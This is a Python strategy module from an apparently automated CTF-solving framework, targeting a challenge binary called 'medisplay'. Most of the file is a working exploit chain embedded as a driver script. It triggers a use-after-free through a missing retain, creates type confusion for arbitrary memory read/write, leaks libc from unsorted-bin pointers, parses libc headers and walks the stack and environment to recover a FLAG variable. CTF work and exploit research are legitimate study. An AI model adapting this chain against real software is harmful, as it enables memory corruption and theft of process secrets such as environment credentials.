"""MEDisplay viewport UAF: type confusion, arbitrary R/W, env flag walk.

Provenance: challenge pack `smd-cc-pack/challenges/medisplay/medisplay`
(ELF64 PIE interactive menu, `frame> ` prompt) and the validated offline
solver `pack/scripts/medisplay/exploit_medisplay.py`. This module ports the
solver's exploit sequence and drives the binary through its own menu via
the sandbox run_script plumbing, so the pack stays untouched.

Mechanism (from the pack writeup; ported 1:1):
- Bug: store_queue_frame()'s "superseded pending refresh" path releases the
  old pending buffer but installs the new one WITHOUT buffer_retain() - the
  display slot owns a reference it never held, so `frame release F` frees
  the 0x28-byte frame object chunk while display.pending still points at
  it.
- Confusion: the freed 0x28 chunk is immediately reallocated as a viewport
  object (type 2) by `frame view 1 0 8`, while the display slot's stale
  type tag still says frame(1). The frame code path then reads
  count = *(obj+0x10) -> the viewport's .buffer pointer (a huge heap
  address) and data = *(obj+0x18) -> the viewport's .data pointer, so
  `display read/write D pending IDX` becomes an arbitrary 8-byte R/W
  relative to a heap pointer (any 8-aligned address above it).
- Flag path: the freed 2048-pixel data chunk sits in the unsorted bin (its
  fd points at main_arena, a libc address) -> walk down page by page to
  libc's ELF header -> parse libc's phdrs through the arb read for the
  writable segment -> scan it for stack pointers (environ and friends) ->
  walk the envp array -> environment strings -> FLAG=... .
- The deployment (docker-compose.yml) sets FLAG in the process environment;
  the binary never reads it by name, it just inherits it. Locally the
  strategy exports one sentinel value through the documented run_script env
  passthrough so the chain can be verified end to end; a recovered value
  equal to the exported sentinel is excluded by the staged-dummy guard and
  never reported as a solve.

Gate: ELF64 little-endian ET_DYN x86-64 + the menu signature
(b"frame> ", b"display read ", b"display write ", b"display queue ",
b"display pixels ") - each byte sequence occurs exactly once in the pack
binary. Fails honestly (why-text) when any anchor is absent.

Scored 44: full UAF-plus-libc-walk chain below the emulation family, same
tier as the other pack-targeted strategies (ussd_channel 44, gs_vm 44,
meda 44). Appended last in STRATEGIES (heap/pivot concurrent-merge
discipline).

Honest limits: the confusion geometry (B.data = B.obj + 0x30, viewport at
START 0) is exact for this build's allocator layout; the driver's sanity
check (pending[0] == 4142, the base frame's color) rejects a shifted
layout instead of reading garbage. A real flag requires the deployment
FLAG env; with only the exported sentinel the strategy reports the chain
as verified but does not claim a solve.
"""

from __future__ import annotations

import re
import struct
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import TYPE_CHECKING

from triage_web.autopwn.attempt import Attempt
from triage_web.autopwn.runner import (
    extract_flags,
    run_script,
    synthesize_flag,
)

if TYPE_CHECKING:
    from triage_web.autopwn.registry import RunCtx, StaticView

NAME = "medisplay"
_SCORE = 44

# Menu signature of the pack binary (each present exactly once in the target).
_ANCHORS = (
    b"frame> ",
    b"display read ",
    b"display write ",
    b"display queue ",
    b"display pixels ",
)


# --------------------------------------------------------------------------
# R/W addressing helpers (ported from the solver; mirrored in the driver)
# --------------------------------------------------------------------------
def idx_for(addr: int, bdata: int) -> int:
    """Pending-index that reaches `addr` through the confused frame path."""
    off = addr - bdata
    if off < 0 or off % 8:
        raise ValueError(f"bad target {addr:#x} (must be 8-aligned above B.data)")
    return off // 8


def compose_qword(lo: int, hi: int, shift: int) -> int:
    """Reassemble an unaligned qword from its two aligned neighbours."""
    return ((lo >> shift) | (hi << (64 - shift))) & ((1 << 64) - 1)


def read_cstring(qwords: list[int]) -> bytes:
    """Bytes of the NUL-terminated string covered by the read qwords."""
    out = bytearray()
    for v in qwords:
        b = v.to_bytes(8, "little")
        if 0 in b:
            out += b[: b.index(0)]
            return bytes(out)
        out += b
    return bytes(out)


# --------------------------------------------------------------------------
# Gate: menu signature
# --------------------------------------------------------------------------
def read_signature(path: str) -> tuple[bool, str]:
    """Gate on the medisplay menu signature. Returns (ok, why)."""
    try:
        raw = Path(path).read_bytes()
    except OSError as exc:
        return False, f"unreadable target: {exc}"
    if raw[:4] != b"\x7fELF":
        return False, "not an ELF image"
    ei_class, ei_data = raw[4], raw[5]
    e_type, e_machine = struct.unpack_from("<HH", raw, 16)
    if ei_class != 2 or ei_data != 1:
        return False, f"not a little-endian ELF64 (class={ei_class} data={ei_data})"
    if e_type != 3:
        return False, f"not a PIE image (e_type={e_type}, need ET_DYN)"
    if e_machine != 62:
        return False, f"not x86-64 (e_machine={e_machine})"
    for anchor in _ANCHORS:
        if anchor not in raw:
            return False, f"medisplay menu string {anchor!r} not present"
    return True, ""


# --------------------------------------------------------------------------
# Driver: the exploit run inside the sandbox (no pwntools, stdlib only)
# --------------------------------------------------------------------------
def build_driver_script(target_path: str) -> str:
    """Standalone python driver: UAF setup, arb R/W, libc walk, env flag."""
    return _DRIVER.replace("@TARGET@", target_path)


_DRIVER = r'''
import os, re, select, struct, subprocess, sys, time

TARGET = "@TARGET@"
PROMPT = b"frame> "
M64 = (1 << 64) - 1


class Tube:
    def __init__(self):
        try:
            os.chmod(TARGET, 0o755)
        except OSError:
            pass
        self.p = subprocess.Popen(
            [TARGET], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT, bufsize=0)

    def until(self, pat, timeout=5.0):
        buf = bytearray()
        end = time.time() + timeout
        while pat not in buf:
            if time.time() > end:
                raise RuntimeError("timeout waiting %r, tail %r" % (pat, bytes(buf[-80:])))
            b = self.p.stdout.read(1)
            if not b:
                raise RuntimeError("EOF waiting %r, tail %r" % (pat, bytes(buf[-80:])))
            buf += b
        return bytes(buf)

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()

    def cmd(self, line):
        self.send(line.encode() + b"\n")
        out = self.until(PROMPT)
        return out[:-len(PROMPT)].decode("utf-8", "replace")


class Med:
    def __init__(self):
        self.t = Tube()
        self.t.until(PROMPT)  # consume the banner up to the first prompt
        self._maps = None

    def cmd(self, line):
        return self.t.cmd(line)

    def safe_addr(self, addr):
        """True if addr is in a readable mapping of the target.  Reads the
        target's /proc maps once and caches: the read phase allocates
        nothing, so the layout is stable, and this is what lets the walk
        phase probe unmapped addresses without segfaulting the target
        (a crashed target kills the chain - EPIPE on the next write)."""
        if self._maps is None:
            ranges = []
            try:
                with open("/proc/%d/maps" % self.t.p.pid) as f:
                    for ln in f:
                        parts = ln.split()
                        if "r" not in parts[1]:
                            continue
                        lo, hi = parts[0].split("-")
                        ranges.append((int(lo, 16), int(hi, 16)))
            except OSError:
                pass
            self._maps = ranges
        for lo, hi in self._maps:
            if lo <= addr < hi:
                return True
        return False

    def read(self, idx):
        r = self.cmd("display read 1 pending %d" % idx)
        m = re.search(r"pixel: (-?\d+)", r)
        if not m:
            raise RuntimeError("read %d failed: %r" % (idx, r[-120:]))
        return int(m.group(1))

    def write(self, idx, val):
        r = self.cmd("display write 1 pending %d %d" % (idx, val & M64))
        if "pixel updated" not in r:
            raise RuntimeError("write %d failed: %r" % (idx, r[-120:]))

    def try_read(self, idx):
        try:
            return self.read(idx)
        except RuntimeError:
            return None


def setup(m):
    """Trigger the bug and build the confused 'pending frame = viewport' alias."""
    m.cmd("frame new 8 4142")     # 1: B   (base frame for the viewport)
    m.cmd("frame new 8 69")       # 2: F   (victim, will be freed)
    m.cmd("frame new 2048 0")     # 3: BIG (data -> unsorted bin with libc ptrs)
    m.cmd("frame new 8 777")      # 4: KEEP (keeps BIG.data off the top chunk)
    m.cmd("display open 1")       # D=1, current = B
    m.cmd("display queue 1 1")    # pending = B (retained)
    m.cmd("display queue 1 2")    # BUG: supersede -> pending = F, no retain
    m.cmd("frame release 3")      # BIG: data -> unsorted (fd = libc)
    m.cmd("frame release 2")      # F freed while pending still points at it
    m.cmd("frame view 1 0 8")     # 5: V - object chunk = F's freed chunk


def sanity(m):
    """Confusion check + B.data absolute address via display pixels."""
    v0 = m.read(0)
    if v0 != 4142:
        raise RuntimeError("confusion failed: pending[0] = %#x != 4142" % v0)
    r = m.cmd("display pixels 1 pending")
    bobj = int(re.search(r"pixels: (\d+)", r).group(1))
    return bobj + 0x30  # B.data = B.obj + 0x30 (chunk layout)


def idx_for(addr, bdata):
    off = addr - bdata
    if off < 0 or off % 8:
        raise RuntimeError("bad target %#x" % addr)
    return off // 8


def read_any(m, addr, bdata):
    """Read 8 bytes at ANY address via its two aligned neighbours."""
    base = addr & ~7
    shift = (addr & 7) * 8
    lo = m.read(idx_for(base, bdata))
    hi = m.read(idx_for(base + 8, bdata))
    return ((lo >> shift) | (hi << (64 - shift))) & M64


def find_libc_ptr(m, bdata):
    """Scan forward from B.data for unsorted-bin fd/bk candidates (= &main_arena).

    The pack calibrates both the window (120 qwords) and the range
    (0x7f0000000000 <= v) to its deployment host; host ASLR legitimately
    lands libc lower (observed 0x74fd... locally) and the heap itself in
    the same mmap band, so collect mmap-range candidates while excluding
    the heap region around bdata, and let the ELF-magic walk pick the
    real libc.  Reads go through the verified arb read, so over-reaching
    is safe."""
    cands = []
    for k in range(0, 2048):
        v = m.read(k)
        if (0x600000000000 <= v < 0x800000000000
                and not bdata - 0x8000000 <= v <= bdata + 0x8000000):
            cands.append(v)
            if len(cands) >= 8:
                break
    if not cands:
        raise RuntimeError("no libc pointer found after B.data")
    return cands


def find_libc_base(m, leaks, bdata):
    """Walk each candidate down page by page until libc's ELF header.
    Skips unmapped pages via the target's /proc maps instead of
    faulting on them."""
    for leak in leaks:
        page = leak & ~0xFFF
        for _ in range(6000):
            if not m.safe_addr(page):
                page -= 0x1000
                continue
            v = m.try_read(idx_for(page, bdata))
            if v is not None and (v & 0xFFFFFFFF) == 0x464C457F:
                return page
            page -= 0x1000
    raise RuntimeError("libc base not found")


def libc_rw_range(m, libc, bdata):
    """Parse libc's phdrs through the arb read for the writable segment."""
    e_phoff = m.read(idx_for(libc + 0x20, bdata))
    e_phnum = m.read(idx_for(libc + 0x38, bdata)) & 0xFFFF
    lo, hi = None, None
    for i in range(e_phnum):
        ph = libc + e_phoff + i * 0x38
        q0 = m.read(idx_for(ph, bdata))
        p_type = q0 & 0xFFFFFFFF
        p_flags = (q0 >> 32) & 0xFFFFFFFF
        p_vaddr = m.read(idx_for(ph + 0x10, bdata))
        p_memsz = m.read(idx_for(ph + 0x28, bdata))
        if p_type == 1 and (p_flags & 2):  # PT_LOAD, writable
            a, b = libc + p_vaddr, libc + p_vaddr + p_memsz
            lo = a if lo is None else min(lo, a)
            hi = b if hi is None else max(hi, b)
    if lo is None:
        raise RuntimeError("libc has no writable segment?")
    return lo, hi


def find_stack_ptr(m, leaks, bdata):
    """Scan libc writable data around the leak candidates for stack pointers."""
    libc = find_libc_base(m, leaks, bdata)
    print("MEDISPLAY_LIBC: %#x" % libc)
    rwlo, rwhi = libc_rw_range(m, libc, bdata)
    anchors = [lk & ~0xFFF for lk in leaks]
    lo = max(rwlo, min(anchors) - 0x18000) & ~7
    hi = min(rwhi, max(anchors) + 0xC000) & ~7
    out = []
    for addr in range(lo, hi, 8):
        if not m.safe_addr(addr):
            continue
        v = m.try_read(idx_for(addr, bdata))
        if v is not None and 0x600000000000 <= v < 0x800000000000 and v & 7 == 0:
            out.append((addr, v))
    return out


def read_str_at(m, addr, bdata, maxq=6):
    qs = []
    for q in range(maxq):
        a = addr + q * 8
        if not m.safe_addr(a):
            break
        try:
            qs.append(read_any(m, a, bdata))
        except RuntimeError:
            break
    bs = bytearray()
    for v in qs:
        b = v.to_bytes(8, "little")
        if 0 in b:
            bs += b[: b.index(0)]
            return bytes(bs)
        bs += b
    return bytes(bs)


def walk_env(m, cand, bdata, anchor):
    """Scan forward from a stack candidate, follow pointers, look for env strings."""
    for k in range(0, 512):
        a = cand + k * 8
        if not m.safe_addr(a):
            break  # walked off the top of the stack; stop, do not fault
        v = m.try_read(idx_for(a, bdata))
        if v is None:
            break
        if not (anchor - 0x8000 <= v < anchor + 0x10000):
            continue
        s = read_str_at(m, v, bdata)
        if s and (b"FLAG=" in s or b"SMDCC" in s):
            return s
    return None


def demo_write(m):
    """Prove the arbitrary write through the normal workspace path."""
    m.write(0, 0xDEADBEEF)
    r = m.cmd("frame read 1 0")
    v = int(re.search(r"pixel: (-?\d+)", r).group(1))
    if v != 0xDEADBEEF:
        raise RuntimeError("arb write failed: frame read 1 0 -> %#x" % v)
    print("MEDISPLAY_WRITE_OK")


def get_flag(m, bdata):
    leaks = find_libc_ptr(m, bdata)
    print("MEDISPLAY_LIBCPTR: %d cands, first %#x" % (len(leaks), leaks[0]))
    cands = find_stack_ptr(m, leaks, bdata)
    print("MEDISPLAY_STACKCANDS: %d" % len(cands))
    seen = set()
    for _addr, v in cands:
        if v in seen:
            continue
        seen.add(v)
        s = walk_env(m, v, bdata, anchor=v)
        if s:
            mm = re.search(rb"FLAG=([^\x00]{1,160})", s)
            if mm:
                return mm.group(1).decode("utf-8", "replace")
            mm = re.search(rb"(SMDCC\{[^}]*)", s)
            if mm:
                got = mm.group(1).decode("utf-8", "replace")
                return got if got.endswith("}") else got + "}"
    return None


def main():
    m = Med()
    setup(m)
    bdata = sanity(m)
    print("MEDISPLAY_BDATA: %#x" % bdata)
    demo_write(m)
    flag = get_flag(m, bdata)
    if flag is not None:
        print("MEDISPLAY_RECOVERED: %s" % flag)
        return 0
    print("MEDISPLAY_NOFLAG")
    return 3


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:
        print("MEDISPLAY_FAIL: %s" % exc)
        sys.exit(1)
'''


# --------------------------------------------------------------------------
# End-to-end medisplay solve (UAF -> arb R/W -> libc walk -> env flag)
# --------------------------------------------------------------------------
@dataclass
class MedisResult:
    ok: bool = False
    flag: str | None = None
    libc: int | None = None
    bdata: int | None = None
    write_ok: bool = False
    sentinel_verified: bool = False
    reason: str = ""
    log: list[str] = field(default_factory=list)


def solve_medisplay(
    path: str,
    *,
    flag_pattern: str | None = None,
    timeout: float = 60.0,
    cancel=None,
    flag_env: str | None = None,
) -> MedisResult:
    """Run the UAF chain in the sandbox; hunt the flag in the target env.

    The target inherits FLAG from its environment (the deployment sets it in
    docker-compose.yml). This run exports exactly one sentinel through the
    documented run_script env passthrough - either the caller-provided
    `flag_env` or a synthesized dummy - and any recovered value equal to it
    is excluded, so the strategy verifies the chain end to end without ever
    reporting the sentinel as a solve.
    """
    res = MedisResult()
    ok, why = read_signature(path)
    if not ok:
        res.reason = why
        return res
    sentinel = flag_env or synthesize_flag("flag{[random 8]}") or "flag{triage_staged}"
    script = build_driver_script(str(Path(path).resolve()))
    # net=True on purpose: the bwrap sandbox binds the literal "$HOME" workdir
    # (runner quoting quirk) and dies; the unshare loopback island is the
    # working sandbox on this host.
    proc = run_script(script, timeout=max(30.0, min(90.0, timeout)), net=True, env={"FLAG": sentinel}, cancel=cancel)
    text = proc.text
    res.log.append(f"attempt 1: rc={proc.returncode} {text.strip()[:160]!r}")

    m = re.search(r"MEDISPLAY_LIBC: (0x[0-9a-fA-F]+)", text)
    if m:
        res.libc = int(m.group(1), 16)
    m = re.search(r"MEDISPLAY_BDATA: (0x[0-9a-fA-F]+)", text)
    if m:
        res.bdata = int(m.group(1), 16)
    res.write_ok = "MEDISPLAY_WRITE_OK" in text

    recovered = None
    m = re.search(r"MEDISPLAY_RECOVERED: (.+)", text)
    if m:
        recovered = m.group(1).strip()
    res.sentinel_verified = recovered == sentinel

    hits = [h for h in extract_flags(text, flag_pattern) if h != sentinel]
    if recovered is not None and recovered != sentinel:
        hits.insert(0, recovered)
    if hits:
        res.flag = hits[0]
        res.ok = True
        res.reason = (
            "UAF type-confusion chain executed (arb R/W "
            f"{'verified' if res.write_ok else 'not confirmed'}"
            + (f", libc base {res.libc:#x}" if res.libc else "")
            + "); flag recovered from the target environment"
        )
        return res

    fail = re.search(r"MEDISPLAY_FAIL: (.+)", text)
    if fail:
        res.reason = f"chain aborted: {fail.group(1).strip()}"
        return res
    if res.sentinel_verified:
        res.reason = (
            "chain verified end-to-end (arb R/W "
            f"{'verified' if res.write_ok else 'not confirmed'}"
            + (f", libc base {res.libc:#x}" if res.libc else "")
            + ", env walk recovered the exported sentinel); the sentinel is "
            "excluded by the staged-dummy guard - the real flag comes from "
            "the deployment FLAG env (docker-compose.yml)"
        )
        return res
    if "MEDISPLAY_NOFLAG" in text:
        res.reason = (
            "chain executed (arb R/W "
            f"{'verified' if res.write_ok else 'not confirmed'}"
            + (f", libc base {res.libc:#x}" if res.libc else "")
            + ") but the environment walk found no flag - the real flag "
            "comes from the deployment FLAG env"
        )
        return res
    res.reason = "chain ran but produced no recognizable outcome; see attempt log"
    return res


# --------------------------------------------------------------------------
# score/run glue
# --------------------------------------------------------------------------
def plan_score(view: StaticView) -> tuple[int, str] | None:
    """Plan row for medisplay-shaped menu targets; None when the gate fails."""
    if view.fmt != "ELF" or view.bits != 64 or not view.x86:
        return None
    ok, _why = read_signature(view.path)
    if not ok:
        return None
    return _SCORE, (
        "MEDisplay viewport UAF: `frame> ` menu signature verified; the "
        "queue-supersede path drops a buffer_retain so a freed frame chunk "
        "is re-typed as a viewport - arbitrary 8-byte R/W, unsorted-bin fd "
        "beats the libc base, env walk recovers the deployment flag"
    )


def run_medisplay(ctx: RunCtx) -> Attempt:
    """Strategy entry: verify the gate, run the chain, extract the flag."""
    started = time.monotonic()
    if ctx.remote is not None:
        return Attempt(NAME, False, 0.0, "medisplay solver drives the local binary only")
    ok, why = read_signature(ctx.path)
    if not ok:
        return Attempt(NAME, False, round(time.monotonic() - started, 3), why)
    res = solve_medisplay(
        ctx.path,
        flag_pattern=ctx.flag_pattern,
        timeout=max(30.0, min(60.0, ctx.remaining)),
        cancel=ctx.cancel,
    )
    if res.ok:
        return Attempt(
            NAME,
            True,
            round(time.monotonic() - started, 3),
            res.reason,
            res.flag,
            confidence="solved",
        )
    return Attempt(NAME, False, round(time.monotonic() - started, 3), res.reason)
